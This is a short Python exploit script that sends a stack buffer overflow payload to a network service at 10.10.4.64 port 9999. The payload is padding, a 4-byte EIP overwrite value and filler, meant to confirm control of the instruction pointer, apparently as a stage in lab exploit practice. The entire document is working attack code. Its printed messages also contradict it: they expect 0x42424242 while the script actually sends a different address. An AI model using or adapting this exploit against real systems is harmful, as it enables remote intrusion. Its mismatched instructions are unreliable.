#!/usr/bin/env python3
import socket

TARGET_IP   = "10.10.4.64"  # CHANGE
TARGET_PORT = 9999

OFFSET_EIP  = 152          # CHANGE: the exact EIP offset you discovered

def main():
    padding  = b"A" * OFFSET_EIP
    # eip_test = b"BBBB"      # 0x42424242
    eip_test = b"\xA7\x14\x5C\x74"
    tail     = b"C" * 20

    payload = padding + eip_test + tail

    print(f"[*] Sending {len(payload)} bytes to confirm EIP overwrite...")
    s = socket.socket()
    s.connect((TARGET_IP, TARGET_PORT))
    s.sendall(payload)
    s.close()

    print("[*] Check the crash:")
    print("  - EIP should be 0x42424242 (BBBB).")
    print("  - If yes, OFFSET_EIP is correct.")
    print("  - If not, adjust OFFSET_EIP and try again.")

if __name__ == "__main__":
    main()
